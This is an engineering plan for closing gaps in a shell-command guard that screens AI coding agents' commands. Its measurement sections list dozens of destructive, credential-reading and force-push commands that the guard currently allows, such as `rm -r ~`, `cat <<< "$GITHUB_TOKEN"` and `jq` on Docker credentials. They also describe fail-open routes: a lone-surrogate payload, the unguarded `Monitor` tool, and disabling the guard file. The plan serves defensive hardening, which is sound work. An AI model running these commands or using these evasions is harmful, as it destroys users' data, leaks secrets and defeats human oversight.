# PLAN — close the command-guard gaps two reviews found

> **Status: rev 3 (2026-12-26), adopted by the owner on 2026-12-26 and run by the plan runner on
> `session/spill-guard-s1` under §2, items 6 to 9.** Every unit §4.1 lists is approved, to run in §4's
> order (§2, item 1).
> **G0 is done (2026-11-10).**
> **G1 is done (2026-12-25).**
> **G2 is done (2026-12-26).**
> **G16 is done (2026-12-26).**
> **G20 is done (2026-12-26).**
> **G17 is done (2026-12-26).**
> **G9a is done (2026-12-26).** The commands it measured are in `2026-11-10-command-guard-gap-review-g9a-corpus.txt`; it added no finding.
> **G18a is done (2026-12-26).** It added no finding.
> **G18b is done (2026-12-26).** It added findings F17 and F18, now unit G24.
> **G19 is done (2026-12-26).** It added findings F19 to F21, now unit G25.
> **G3 is done (2026-12-26).** It added no finding. F2's case (b) stays open in §8.
> **G15 is done (2026-12-26).** It added no finding.
> **G21 is done (2026-12-26).** It added no finding.
> **G5a is done (2026-12-27).** It added finding F22, now unit G26.
> The next unit is G10a.
> The one entry in §4.2 is deferred and is not run. Once every unit in §4.1 is done, no unit is left to run.
> **Do not archive or delete this file in any unit**: the runner reads each unit's done marker here.
> **Every measurement in §3 is re-taken when the unit that acts on it starts.** The text-only
> shapes §3.14 lists were replayed on 2026-12-26, after the cc-safety-net plan's last unit, and none had changed.
> **The incident bar does not gate a command-guard gap** (§2, item 3): what gates a unit is what it would newly
> refuse, not whether the loss has happened yet.

The plan is provisional while it is live. Its durable outcomes go to Changelog lines and ledger
rows. Code cites ledger rows and never this file, and no ledger row may cite this file's path.
When the work is done, this file goes to `docs/history/` or is deleted, as `docs/PROTOCOLS.md` →
**Session discipline** 5 says for a plan a runner drives: never in the last unit's own commit (§2, item 8).

Unit names carry a `G` prefix (for *gap*). That keeps them distinct from the owner-queue-closure
plan's Units 0–4, the research-gaps plan's `H` units, the spill-guard plan's `S` units and the
cc-safety-net plan's `N` units. G0 and G1 are the owner's "unit 0" and "unit 1".

## 1. Sources, and what was left out on purpose

Two reviews of `scripts/command-guard.sh`, both asked for by the owner on 2026-11-10:

- **This session's read.** The header, the parsers up to the heredoc walker, every rail, the
  destructive dispatcher, and the hook, pre-push and pre-task entry points. It was made at
  `3b1d88f`, on a checkout two releases behind; the guard's logic changes from there to
  `8b7c836` were then read as a diff, and every measurement in §3 was re-taken at `8b7c836`.
  **Not read:** the heredoc walker's body (`heredoc_walk`, `heredoc_bodies`), the `cmd.exe` and
  PowerShell arms (`cmd_lower` through `check_powershell_command`) and the self-test. Nothing
  below is a claim about those.
- **An external review the owner relayed** (Gemini; fourteen findings). It is data, not
  authority (`AGENTS.md` → **Working guidance**): each finding was re-checked against this tree
  before it was accepted, and §6 gives the outcome one by one. Two do not hold as written.

**Left out, because something already carries it.** This plan does not restate:

- what the guard's own header lists under *WHAT THIS GUARD DOES NOT CATCH*;
- the spill-guard plan: options on the wrappers the guard already peels (S6a), new wrapper
  families (S6b), kubeconfig names (S6c), refusal text that repeats an operand (S1), and its
  considered-and-not-planned list;
- the cc-safety-net plan: a listed secret sent off the machine (N3), credential stores at a
  fixed path (N4a, N4b), the `git checkout` spellings of `git restore` (N5), the string after
  `bash -c` (N7a, N7b), `find` (N8), the metadata endpoints (N6a, N6b), the verbs it adds or defers (N9a, N9b, N9), and its not-taken list;
- two items the Owner queue held on 2026-11-10: a quote inside backticks, a finding of this
  plan since 2026-12-04 (§8, F1), and the payload parser on a non-UTF-8 code page (**DD-069**);
- the research-gaps plan's host-sandbox units (H4a, H4b);
- the STATE **Decided non-items**. Two of them bound the designs here: a guard never opens a
  file to classify a command (**DB-027**), and no script detects a host or a session through
  one vendor's variables (**DA-022**).

**Since rev 1, all three older plans finished**, the cc-safety-net plan on 2026-12-25, so the units named above have
landed or are ledger rows (**DD-198** to **DD-212**). S1, S6a, H4a and H4b have landed; S6b and S6c are deferred ledger rows
(**DD-193**, **DD-194**). The payload parser on a non-UTF-8 code page is no queue item but a decided
non-item (**DD-106**) until a Windows host can test it.

§5 lists what a review raised that landed in one of those. Two units here deliberately reopen
something another plan declined, and say so where they do it (G9b, G10a).

## 2. Owner decisions

1. **Whether to adopt this plan, and which units.** **Answered by the owner on 2026-12-26: all units, run by the
   plan runner, every review by Neon and forks to Carbon, and the session may decide, fix and resume a stuck run**
   (**DD-213**). It approves every unit §4.1 lists, F9 to F11 as G20 to G22 included. The §4.2 entry stays deferred.
   Only units on this plan's own subject may be added (item 9).
2. **G1's reviewer and mandate.** Settled: G1 was one Gemini 4 Neon review at `-e high` over this plan and the
   cc-safety-net plan, with authority to overturn either plan's decisions, and it has run (§9).
3. **Whether the incident bar gates these gaps. Answered by the owner, 2026-11-10: it does
   not.** In the owner's words: "I'd warn against the incident bar for the command guard. You
   don't want to delete the root of the drive, read a .env before thinking on how to guard
   against it." So no unit here waits for a report that the loss happened. §4 still says of
   each gap whether it is a **defect** (the script failing to do what its own text, or a ledger
   row it cites, says it does) or a **widening** (a new member of a list, or a rail on a new
   surface), because the two cost differently. A widening spends the false-positive budget the
   guard's design rules are built around, so each one states what ordinary work it would newly
   refuse and measures that before it ships. That measurement is the gate, in the incident's
   place.

   **Left open by that answer, and the owner's:**
   - Three texts said the opposite: `docs/RUNBOOK.md` → **Add a guard**, the guard header's
     data-plane bullet (**DC-027**) and the research-gaps plan's lesson 1. **Legislated
     2026-11-13** in a rule-review unit of its own: P13 now carries the exception, those three
     texts and `CONTRIBUTING.md` point at it, and **DD-074** records it. A unit's ledger row
     cites **DD-074** as its basis. The scope is `command-guard.sh` in every mode — the hook,
     machine mode and the pre-push rail — and no other rail (owner, 2026-11-13).
   - How far the answer reaches into the other plans. The cc-safety-net plan deferred N9 and N6b
     on that bar and N8 on **DD-018**. The 2026-11-13 unit struck the bar as N9's and N6b's
     basis and promoted neither: G1 decided them on
     2026-12-25: N6b and, from N9, N9a and N9b are units; the rest of N9 is deferred or declined. N8 is unchanged.
4. **Order against the other plans.** Those plans are finished and their units have landed, so §4's order is the only one.
5. **One fresh-context reviewer per unit.** **Answered: approved, for every unit** (the owner's standing go-ahead
   of 2026-11-09), one pass each, run as item 8 says. Every code unit changes a shipped script or guard
   semantics, so each is in **Rule-review protocol** scope.
6. **Forks go to Gemini 4 Carbon, not to the owner** (owner, 2026-12-26), as in the cc-safety-net plan (**DD-196**). This
   covers the four fork kinds of `docs/PROTOCOLS.md` → **Session discipline** 7 and every fork a unit's text names, for
   the units item 1 approves and those item 9 adds, only.
   - The unit puts all its forks to Carbon in one `neon-advisor` call, each with its options, what was measured and
     the session's recommendation, applies the choice, and records it with Carbon's reason in the unit's ledger row.
     At most one call per unit; when `.orch/neon.sh usage` shows under 20% of the 5-hour window left, ask Neon at `-e high` instead.
   - Routine engineering judgement inside a unit's scope is not a fork and needs no call.
   - Not Carbon's: what a binding procedure or a standing decision reserves to the owner. That is a leaked
     credential (**Incident: leaked credential**), a second review pass or a unit whose pass could not run
     (**Rule-review protocol**), a blocker that survives two retries (**Session discipline** 6), installing or
     refreshing a machine-mode copy (**DD-066**), a new dependency, reopening a Decided non-item or a deferred ledger row,
     setting an approved unit aside, and a guard that opens a file to classify it (**DB-027**). The unit follows that
     procedure and the run stops there: it commits the record, the runner parks, and it does not push.
   - A fork may choose the smallest option its text names, that a member stays out or that only prose changes; that
     finishes the unit and is not setting it aside.
   - A finding outside a unit's scope is placed by item 9, never put to Carbon for approval.
   - The hard boundaries in `AGENTS.md` are not forks and still bind.
7. **Version semantics** stay provisional until each unit's final behaviour is known (**Session discipline** 7(c)).
   The unit follows `CONTRIBUTING.md`, folds its entry into the changelog's top version while that has no tag on
   `origin`, and raises that version when its own change calls for more. An ambiguous call is a fork (item 6).
8. **How a unit runs under the plan runner.**
   - **Reviewer:** item 5's one pass is Gemini 4 Neon at `-e high` through `.orch/neon.sh`, with the rule-review
     mandate where the diff, or what the unit was set to change, is in its scope (**Session discipline** 10), run by the unit's own session, and it blocks. It is also the review the
     runner asks for before a commit: one pass, not two, and the corrected diff is not reviewed again. `.orch/neon.sh rules`
     calls nobody when no `RULE_FILES` path changed; such a unit gives the mandate to `.orch/neon.sh ask -e high`. No other
     reviewer is used. With no Neon quota the unit does not commit unreviewed work; it stops as the runner's brief says.
   - **Commit, never push.** The runner runs the full ladder itself and pushes only on green. The unit still runs the
     ladder before its commit (`--guards-only` for a docs-only unit) and `--guards-only` after it.
   - **Done marker:** in the unit's commit, append `: done <date>` to the unit's heading, add a line
     `> **<unit> is done (<date>).**` to the Status block, and move "The next unit is" along. Neither line may use the
     words the runner reads as waiting: parked, blocked, unreviewed, Owner queue, needs the owner, waits for or on
     the owner. A unit that did not finish says so with one of them, and why. A unit that ends by finding its change
     not needed is done once its pass has tested that.
   - **`docs/STATE.md`:** a Changelog line, and this plan's finding count when §8 changes.
   - **CI lints with the newest stable shellcheck**, and an older local one passes what CI refuses: four commits of the
     cc-safety-net plan's run were red on CI that way. Where `.orch/tools/shellcheck-stable/` exists, the runner is
     started with it first on `PATH`; the unit checks `shellcheck --version` before its ladder and names it in the commit body.
   - **The last unit's commit also closes the plan**, as **Session discipline** 5 says: triage the findings, write one
     ledger row per deferred or set-aside unit with its reopening condition, and mark the plan finished on its
     `docs/STATE.md` line. The next session on the branch moves this file and the files beside it. The last unit is
     the last in §4's order when it runs. It replaces the "The next unit is" line with
     `> **The plan is finished: every unit in §4.1 is done.**`
9. **Findings become units, in scope only and up to an end point** (the owner's rule of 2026-12-24, **DD-179**, and of
   2026-12-26: only units that belong to this plan). This is the approval in advance that **Session discipline** 5,
   step 3 allows, for this plan only.
   - **In scope** is a gap or a false refusal in what `scripts/command-guard.sh`, its pre-push hook or its adapters
     judge, with a measurement and a `Check:`. The unit writes it to §8, with the sentence on why it is none of the four
     fork kinds, and in the same commit adds it to §4.1 as a `####` heading with the next free `G` number: defect or
     widening, scope, what must not change, fixtures, effect on machine mode, acceptance. It places it both in §4's
     order line and at that position in §4.1, moves "The next unit is" where that changes, and updates the count in
     `docs/STATE.md`. It is approved as written there.
   - **Place:** a defect goes right before G12a and a widening right before G13, or, where that unit has run, right
     before the first unit not done, or else last; either goes behind a unit it depends on.
   - It is no unit when it reopens a deferred or declined item (§4.2, `docs/STATE.md` → **Decided non-items**, a ledger row).
     It then goes to §8 with a reopening condition.
   - **The end point:** a finding made by a unit that was itself added under this item is no unit, nor is one the plan's last unit makes. It goes to §8 with a
     condition a session could observe that reopens it. So does one that restates a miss a unit documented and
     accepted, unless a new measurement shows an ordinary command reaching it.
   - **Out of scope,** `scripts/redact.sh`, the ladder, CI and every other subject: a ledger row with a reopening
     condition, and never a unit here.
   - What cannot wait or only the owner can do still goes to the Owner queue (**Session discipline** 5, step 1).

## 3. What was measured

**Method (2026-11-10, at `8b7c836`; bash 5.2.21, git 2.43.0, GNU coreutils 9.4, Python 3.13,
`HOME=/root`).**

- Guard shapes went to `scripts/command-guard.sh --command` with every `*_ADVISORY_STATE`
  variable pointing into a fresh `mktemp -d` per shape, three runs each. **DENY** is refused on
  all three, **ADV** refused once and then allowed, **ALLOW** allowed on the first run. No
  shape below was refused exactly twice. The guard ran; the candidate command never did.
- Hook shapes went to the guard's stdin as a JSON payload; the result is its exit status
  (2 blocked, 0 allowed or not judged).
- Everything that really executed (pushes, a `chmod`, an `rm -r`) ran inside a `mktemp -d`
  tree against a throwaway bare repository, with a copy of the guard.
- No credential existed in these runs: every secret-shaped name is an unset variable or a path
  that was never opened.
- The probe scripts lived in the session's scratch space and are not committed. Every
  single-shape row replays with one `--command` call; §3.12 gives the recipes for the rest.

### 3.1 The pre-push rail allows the force push it was built for

| Situation | Outcome | Control |
|---|---|---|
| A full clone (`git rev-parse --is-shallow-repository` says `false`). Another clone pushed a commit to the branch. This clone never fetched it, committed something else, and ran `git push --force origin session/x` with the AMH wrapper installed | push exit 0; the remote tip went from the other clone's commit to this one's | the same push once the remote tip had been fetched: push exit 1, tip unchanged |
| That control again after `chmod -x scripts/command-guard.sh` | push exit 0; the other clone's commit overwritten | — |

**Reading.** `prepush_is_ancestor` maps every `git merge-base --is-ancestor` status other than 0
or 1 to "undetermined", and undetermined fails open. The header files that under "a shallow
clone's missing objects". A remote tip absent from a **full** clone's object store is the
ordinary case of a branch someone else advanced, and there the answer is decidable: a commit
this clone does not have cannot be an ancestor of one it does. It is also the case in which git
refuses a plain push and `--force` is the natural retry, on exactly the hook-less agent for
which this rail is the only one (`AGENTS.md` → **Working guidance**).

The wrapper `scripts/session-start.sh` installs tests `[ -x "$root/scripts/command-guard.sh" ]`
and exits 0 otherwise, then runs the script through `bash`, which needs no execute bit. The
Claude adapter's own comment gives a lost executable bit as the reason its hooks go through
`bash`; here the same loss switches the rail off in silence. And `install_prepush_hook` returns
as soon as it finds its own marker in an existing hook, so a corrected wrapper would never
reach a checkout that already has one (read, not run).

### 3.2 The hook does not judge every shell payload it is handed

| Payload (`tool_input.command` is `printenv` unless said) | Exit |
|---|---|
| control: `tool_name` `Bash` | 2 |
| `tool_name` `Monitor` | 0 |
| `command` given as an argv array | 0 |
| the command ends in ` # \ud83d` (a lone surrogate escape) | 0 |
| no `python3` on `PATH`; `"description":"command"` sits before `"command"` | 0 |
| no `python3`; a nested `{"command":1}` sits before `"command"` | 0 |
| no `python3`; `"description":"run command for build"` first (the external review's example) | 2 — not reproduced |

**Reading.** **DD-069** records the parser's swallowed encode or decode error on a
non-UTF-8 code page, "measured only as the mechanism"; **DD-106** closed it until a Windows host can test it.
The surrogate row is the same swallow on the host in front of us, with no code page involved:
`print` cannot encode a lone surrogate, the `except` catches it, and the command passes
unjudged. It also bounds the fix that row proposes, because writing UTF-8 bytes raises on a lone
surrogate unless the encoder is told how to treat one. The argv-array row is a `command` that
is not a string, printed as its Python form and judged as that.

In the fallback, `json_command_string` cuts at the first `"command"` after `"tool_input"`,
whatever it is. A string value that is exactly `command`, or a nested key of that name, lands
on a character that is not `:` and the decoder gives up, which is the fail-open path.

**Since rev 1** `extract_command` also reads the Gemini CLI's and Antigravity's payloads (**DD-113**), and the
fallback decoder takes the outer and the inner key, so its depth error reaches both. A `command` that is no
string is judged as its Python form for Claude and Codex, and for the other two answered as nothing to judge.

**The tool surface.** This host lists a tool named `Monitor` whose schema describes its
`command` field as "Shell command or script". Both Claude fragments, the project adapter and
the machine-mode one, match the `Bash` and `PowerShell` tools only, and `extract_command` accepts
those two names only for a payload of that shape. On this host the spawn tool is also listed as `Agent`, while the
adapter's spawn matcher is `Task`. What the host does with either was observed on 2026-12-26 (§3.14).

### 3.3 The forge rail: three spellings, and an inventory with a client-shaped hole

| Shape | Verdict | Same operation, as the rail reads it |
|---|---|---|
| `gh api -X DELETE /repos/o/r`; `gh api -X PATCH /repos/o/r -f default_branch=dev` | ALLOW | `gh api -X DELETE repos/o/r`: DENY |
| `gh api -X DELETE 'repos/o/r/actions/caches?key=k'` | ALLOW | the storage class matches `/actions/caches/` only without a query string |
| `curl -X DELETE http://api.github.com/repos/o/r` | ALLOW | `https://`: DENY |
| `gh repo delete o/r --yes`; `gh repo edit o/r --visibility public …`; `gh release create v1.0.0`; `gh release delete v1.0.0 --yes --cleanup-tag`; `gh secret set X --body x`; `gh variable set …`; `gh pr merge 12 --squash --admin`; `gh workflow run deploy.yml` | ALLOW | each is a class the rail denies through `gh api` |
| `gh api -X PUT repos/o/r/pulls/12/merge`; `-X POST repos/o/r/merges`; `-X PUT repos/o/r/contents/README.md … -f branch=main`; `-X PUT repos/o/r/collaborators/someone -f permission=admin` | ALLOW | `-X DELETE repos/o/r/branches/main/protection`: DENY |
| `gh api graphql -f query='mutation { deleteBranchProtectionRule(…) }'`; `mergePullRequest`; `createCommitOnBranch` on `main` | ALLOW | `deleteRef`: DENY |
| `curl -X DELETE` against a GitHub Enterprise or self-hosted GitLab host; `glab api -X DELETE projects/1` | ALLOW | — |

**Reading.** The first three rows are spellings of operations the rail already denies: the
repository-root arm matches `repos/*/*` and the documented spelling starts with a slash; the
class match keeps the query string the path match strips; the scheme is matched as `https://`.
The rest is inventory. The header says what this rail cannot see (application code, a script,
an alias, a shell string, a UI). It does not say that the forge's own client reaches the same
operations by subcommand, or that merging into the default branch and committing to it through
the API are outside every class, though the push rail and the constitution both treat the
default branch as the owner's.

### 3.4 The subagent rail is a toggle, not an advisory per spawn

Four consecutive `--pre-task` calls sharing one state file: exit 2, 0, 2, 0. The state says
"the next call may pass", not "this spawn was advised". Two spawn calls issued together
therefore come out as: the first refused, the second through with no advisory of its own, and
the first refused again on its rerun. The header says the rail "advises every spawn". The order
in which a host runs hooks for calls issued in one turn was not observed (§7).

### 3.5 The `.env` and key advisories are spent by text that names no file

| Sequence, one state file | Exits |
|---|---|
| `node -e "console.log(process.env.NODE_ENV)"`, then `python3 -c "print(open('.env').read())"` | 2, then 0 |
| `grep -rn "os.environ" src/`, then the same `python3 -c` read | 2, then 0 |

**Reading.** The dotenv tier matches `*.env*` over the whole command text, so `process.env`,
`os.environ` and a commit message that mentions the file all spend it, once per session. The
destructive, interpreter and hook-file tiers were each moved to a per-target or per-text key
for the reason **DB-030** records; these two were not. The header's INTERPRETERS bullet calls
the interpreter read "the widest hole" and rests it on this speed bump.

### 3.6 Secret values the rail lets through

**Names.** `echo` of `"$DATABASE_URL"`, `$PGPASSWORD`, `$MYSQL_PWD`, `$SECRET_KEY_BASE`,
`$GH_PAT`, `$DB_PASS`, `$REDIS_URL`, `$SENTRY_DSN`, `$SLACK_WEBHOOK_URL`, `$OPENAI_APIKEY`,
`$API_KEYS`, `$JWT_SECRETS` and `$SSH_PASSPHRASE`: all ALLOW, and so is
`declare -p DATABASE_URL`. Control: `echo $GITHUB_TOKEN` and `declare -p GITHUB_TOKEN`, DENY.
`is_secret_name` compares the last underscore-delimited component with six words, so a
component such as `PGPASSWORD`, a plural, and every connection string miss. The guard's own
data-plane advisory tells the agent to print the `DATABASE_URL` host and "never the whole URL,
which carries a password".

**Printers.** The expansion check runs for `echo`, `printf` and `print` only:

| Shape | Verdict |
|---|---|
| `cat <<< "$GITHUB_TOKEN"`; `wc -c <<< "$GITHUB_TOKEN"` (a length) | ALLOW |
| `set -x; curl -sH "Authorization: Bearer $GITHUB_TOKEN" …`; `bash -x deploy.sh`; `curl -v -H "Authorization: Bearer $GITHUB_TOKEN" …` | ALLOW |

Shell tracing and a client's verbose mode print the expanded value on stderr. Output redaction
sees it only on a call that succeeded, and only in the shapes `scripts/redact.sh` enumerates.

### 3.7 The deletion rail

| Shape | Verdict | Control |
|---|---|---|
| `rm -r ~`; `rm -r /`; `rm --recursive ~/`; `rm -R "$S/base"` | ALLOW | `rm -rf ~`: DENY |
| `cd ~ && rm -rf *`; `cd / && rm -rf *`; `cd $BUILD_DIR && rm -rf *`; `cd ~ && git clean -fdx`; `pushd ~ && rm -rf .` | ADV | `git -C ~ clean -fdx`: DENY |
| `cd ~/.aws && cat credentials`; `cd ~/.kube && cat config`; `cd ~ && cat .npmrc` | ALLOW | `cat ~/.aws/credentials`: DENY |
| `git -C sub -C 'C:\Users\me' clean -fdx`; `git -C sub --work-tree='C:/Users/me' clean -fd` | ADV | the same with `/root`: DENY |
| `python3.12 -c "import shutil; shutil.rmtree('/tmp/dir')"`; `pypy3 -c …`; `uv run python -c …` | ALLOW | `python3 -c …`: ADV |

**Reading.**

- The rail arms on `-r` and `-f` together. Measured in a fixture tree: GNU `rm -r` with stdin
  not a terminal removed a tree holding a mode-444 file without asking. An agent's shell has no
  terminal, so there `-r` alone is as final as `-rf`, and the permanent denial of the root and
  the home directory does not reach it.
- The guard places a git pathspec under `-C` and judges where it lands. It does not place a
  relative operand under a `cd` in the same command, though the directory is in the text. With
  `$BUILD_DIR` unset and unquoted, `cd` goes home, and the advisory's unexpanded-variable
  paragraph stays silent because the `$` is not among `rm`'s operands (read from
  `record_destructive_targets`, not measured). The store rows are the same gap on the secret
  rail; `names_credential_store`'s comment calls `cat .npmrc` run from home something "no word
  in the command can tell", and here a word does.
- `git_place_join` treats a path as anchored when it starts with `/`, `~` or `$`. A Windows
  drive path is joined under the earlier directory, so the target list never sees it. It needs
  a second place option to reach; a lone `-C 'C:\Users\me'` is denied.
- `INTERPRETER_COMMANDS` is matched by exact name.

### 3.8 The guard's own files

`rm .git/hooks/pre-push` is ADV. All of these are ALLOW: `chmod -x scripts/command-guard.sh`,
`rm scripts/command-guard.sh`, `mv scripts/command-guard.sh /tmp/`,
`git rm -q scripts/command-guard.sh`, `git checkout v1.0.0 -- scripts/command-guard.sh`,
`sed -i 's/^DEFAULT_BRANCH=.*/DEFAULT_BRANCH=trunk/' amh.conf`, `rm .claude/settings.json`.

What each costs: without its execute bit the script no longer backs the pre-push rail (§3.1).
In project mode the guard sources `amh.conf` on every call. On a copy of the guard with its own
`amh.conf`: `DEFAULT_BRANCH=master` there made `git push origin main` exit 0, and a trailing
`exit 0` line made `git push --force origin main`, `printenv` and `rm -rf ~` all exit 0. The
header's machine-mode note already says why that mode reads no such file: sourcing it "would
run another file's code". Nothing compares `DEFAULT_BRANCH` with the remote's default branch
(searched `scripts/` for `symbolic-ref` and `origin/HEAD`: fixtures only), so an adopter whose
default is not the configured name has both push rails guarding a branch that does not exist.

**DD-051** states the class — a rail that lives in a file needs the commands that remove the
file judged — and the incident it cites is an agent rewriting the Claude Code hook that guarded
it. The rail that row built covers `.git/hooks/pre-push` only.

### 3.9 The command push rail and refs nobody named

| Shape | Guard | git 2.43 dry run against a throwaway remote |
|---|---|---|
| `git push origin 'refs/heads/*:refs/heads/*'` | ALLOW | updates `refs/heads/main` and creates `session/x` |
| `git push -u origin session/x --tags` | ALLOW | pushes the branch and both local tags |
| `git push --follow-tags origin session/x` | ALLOW | pushes the branch and the annotated tag |
| `git push --prune origin 'refs/heads/session/*:refs/heads/session/*'` | ALLOW | not measured |
| `git push -u origin $(git branch --show-current)` | DENY, "leaves the ref implicit" | a false reason: the command names one |

The rail denies `--all` and `--mirror` because they push "refs you did not name". The pre-push
rail judges resolved refs and stops the default branch and every tag, where it is installed;
this gap is the command rail's alone.

### 3.10 List members

- **Readers.** `jq . ~/.docker/config.json`, `jq -r .auths …` and `yq . ~/.config/gh/hosts.yml`
  are ALLOW, where `cat` on the same files is DENY. On `.env`, `tac`, `rev`, `paste`,
  `hexdump -C`, `jq -R .`, `stat -c %s`, `vim`, `sha224sum`, `b2sum`,
  `git diff --no-index /dev/null`, `git show HEAD:`, `git add -f` and `openssl base64 -in` are
  ADV: the session one-shot and nothing after it.
- **Env-file names.** `cat .envrc`, `cat prod.env` and `head -3 config/secrets.env` are ADV.
- **Store names not in the cc-safety-net plan's table.** `cat ~/.my.cnf`,
  `cat "$APPDATA/GitHub CLI/hosts.yml"` and
  `cat "$APPDATA/gcloud/application_default_credentials.json"` are ALLOW.
- **Process environments.** `ps e` and `ps auxe` are ALLOW. procps-ng 4.0.4's help text gives
  bare `e` as "show the environment after command".
- **Data plane.** `psql -c "DROP TABLE users CASCADE"` and
  `psql -c "ALTER TABLE users DROP COLUMN email"` are ALLOW.

### 3.11 Machine mode

Machine mode keeps the permanent deletion denials and the credential block tier
(**DD-063**), so the gaps in those two reach every project on a machine that installs it.
Measured with `--machine --command`: `rm -rf ~` exits 2; `rm -r ~`, `cd ~ && rm -rf *`,
`echo "$DATABASE_URL"`, `jq . ~/.docker/config.json`, `cd ~/.aws && cat credentials` and
`cat <<< "$GITHUB_TOKEN"` all exit 0. Machine mode has no advisory tier, so the `cd` row is a
silent pass there, where project mode stops it once. Through the machine hook, `rm -rf ~`
followed by a comment holding a lone surrogate exits 0, and so does `rm -rf ~` under
`tool_name` `Monitor`.

### 3.12 Replay recipes for the multi-step rows

```bash
# 3.1 — in a mktemp tree: one bare remote, clones a and b. Copy scripts/command-guard.sh into
# a/scripts/ (chmod +x), write a/amh.conf with DEFAULT_BRANCH=main, and install the wrapper
# lines from scripts/session-start.sh as a/.git/hooks/pre-push. a pushes session/x; b fetches,
# commits, pushes; a commits WITHOUT fetching, then:
git -C a push --force origin session/x; echo "exit $?"
git -C remote.git log -1 --format=%s refs/heads/session/x

# 3.2 — a payload on stdin; the surrogate row:
printf '%s' '{"tool_name":"Bash","tool_input":{"command":"printenv # \ud83d"}}' |
	bash scripts/command-guard.sh; echo "exit $?"
# the no-python rows: PATH set to a directory of symlinks to everything in /usr/bin and /bin
# except python*, then the payload with "description":"command" ahead of "command".

# 3.4 — four calls, one state file:
for n in 1 2 3 4; do
	SUBAGENT_ADVISORY_STATE=/tmp/x/sub bash scripts/command-guard.sh --pre-task </dev/null
	echo "exit $?"
done

# 3.8 — copy scripts/command-guard.sh to D/scripts/, write D/amh.conf, then:
bash D/scripts/command-guard.sh --command 'git push origin main'; echo "exit $?"
```

### 3.13 What G1 measured beyond rev 1 (2026-12-25, `28fef29`)

Text only, by §3's method. The control beside each is DENY.

| Shape | Verdict | Control |
|---|---|---|
| PowerShell: `Remove-Item -Recurse>$null C:\`, `Remove-Item 2>&1 -Recurse C:\`, `2>&1 Remove-Item -Recurse C:\`, `git push>$null --force origin main` | ALLOW | the redirection at the end, behind a blank |
| PowerShell: `Remove-Item -Recurse C:\>$null` | ADV | the same |
| PowerShell: an empty here-string (`@'`, line end, `'@`), then `Remove-Item -Recurse C:\` on the next line | ALLOW | the here-string with a line in it |
| PowerShell: `Get-ChildItem -Path:C:\ \| Remove-Item -Recurse` | ADV | `-Path C:\` |
| PowerShell: `Remove-Item -Recurse \*`, `… \Users` | ADV | `… C:\` |
| `pwsh -Exec Bypass -Command "Remove-Item -Recurse C:\"`; `pwsh -c:"…"` | ALLOW | `-ExecutionPolicy Bypass` |
| `cmd /c "rd,/s,/q,C:\"`; `cmd //c"rd /s /q C:\"` | ALLOW | `cmd /c "rd /s /q C:\"` |
| `cmd /c "rd /s /q \*"` | ADV | the same |
| `cmd /c "git push --force origin main"`; `cmd /c "set"` | ALLOW | the inner push on its own |
| `echo "${x:-"a <<EOF"}"`, which is valid bash and opens no heredoc | DENY | a false refusal |

### 3.14 Replayed on 2026-12-26, at `60f97cc`

Text only, by `scripts/command-guard.sh --command` or `--powershell`, each shape sent twice with fresh state; the two hook rows
by a payload on stdin. Replayed: the `Check:` command of F1, F2 and F6 to F14; two of F4's commands and one of F5's; §3.2's surrogate row;
and one or two shapes for each of G5a, G5b, G7, G8, G9a, G9b, G10a (its `chmod` row), G11, G12a, G12b, G13 and G14. Each verdict is the
one recorded above, so the cc-safety-net plan's units closed none of these. Not replayed: §3.1 (G2), §3.4 (G6), §3.8's `amh.conf` rows
and G10b's subject, F15, and the rows of §3.13 that no `Check:` names.

**The host observation G4 needed,** made the same day with Claude Code 2.1.358 on Linux: a nested `claude -p` in a scratch
directory, whose hooks logged each tool's name and its input's field names. PreToolUse fired for `Monitor`, under that name, matcher
`Monitor` included, with a string `command` beside `description` and `timeout_ms`. The spawn tool arrived as `Agent`, and a hook with the matcher
`Task` fired for it, as one with `Agent` did. So the spawn rail is wired there, and a command given to `Monitor` reaches no command guard.

## 4. The units

**Common rules for every code unit.** Each follows `docs/RUNBOOK.md` → **Change a shipped
script**: the template first, `bash -n`, copy down, `scripts/build-manifest.sh`; a `--self-test`
fixture shown to FAIL against the old script; the **Rule-review protocol** and the full
`scripts/ladder.sh`; a STATE Changelog line, and a ledger row for a durable
bug class or a rail change. Each unit also corrects the header bullet it makes false.

**What a unit that changes a command's verdict uses,** where it applies. A word of the command enters a refusal through `reason_value` (**DD-173**), and one fixture
shows a token in that word redacted. A new self-test helper opens with `st_mine || return 0` (**DD-126**). Prefixes and their
options are stepped over with `prefix_option_width` (**DD-182**). The string behind `bash -c` is judged as a command of its
own (**DD-210**), so a unit pins one fixture that its new verdict reaches it there.

**Acceptance of every code unit (binary),** beside what its own section adds. All five hold:
- where a script's behaviour changes, each fixture for it was seen failing on the old script and passes now;
- every control and every existing fixture passes, with `--machine` cases for what the unit says reaches it;
- the local copy is byte-identical, the manifest is regenerated and the header bullet it makes false is corrected;
- the one review has reported and each finding has an outcome;
- the full `scripts/ladder.sh` is green.

**A corpus** a unit measures over is kept beside this file, named after it with the unit's id, holds no credential, and
does not come from logging live sessions.

**A widening unit carries one more acceptance line,** by §2's item 3: what it newly refuses,
measured over ordinary commands and written in the commit body, with the near-misses that must
stay allowed pinned as fixtures.

**Machine mode.** Each unit states its effect on machine mode (**DD-063**). G3, G8, G9b, G12a,
G15 to G21, G23 to G25 and the permanent-denial half of G9a reach it. G2, G5a, G5b, G6, G7, G10a, G10b, G11, G13, G22 and G26 change
rails it drops. G4, G12b and G14 say for themselves.

**Execution order: G0 → G1 → G2 → G16 → G20 → G17 → G9a → G18a → G18b → G19 → G3 → G15 → G21 → G5a → G10a → G4 → G7 → G23 → G25 → G26 → G12a → G8 →
G9b → G22 → G11 → G12b → G5b → G10b → G24 → G13 → G14 → G6.** The sections of §4.1 stand in this order.
Defects come first, by what they lose, then widenings that cost ordinary work nothing, then those whose cost is
measured first. G2 is the one measured case in which a rail allowed the loss of someone else's commits; an
ordinary command reaches G16 (`git -C $(pwd) push --force`); G11 needs G16's splitter. Carbon placed three on 2026-12-26: G20
follows G16, since both let a force push through; G21 follows G15, which settles what a backslash in a name is; G22 follows
G9b, its cost being measured already. It put G4
last because its host probe might not run; the probe has since run (§3.14), so G4 follows G3 and G10a, the units whose code it shares.
G16 pairs backticks before G17 corrects where one ends, so G16 leaves that rule as it finds it.

### 4.1 Proposed

#### G0 — commit this plan (administrative): done 2026-11-10

Commits this file, with an Owner-queue item to run G1 and a Changelog line. It is docs-only, so
its acceptance is `scripts/ladder.sh --guards-only`. It approves nothing. **Review owed:** none
of its own; G1 is its review.

#### G1 — review of this plan by Gemini 4 Neon at `-e high`: done 2026-12-25

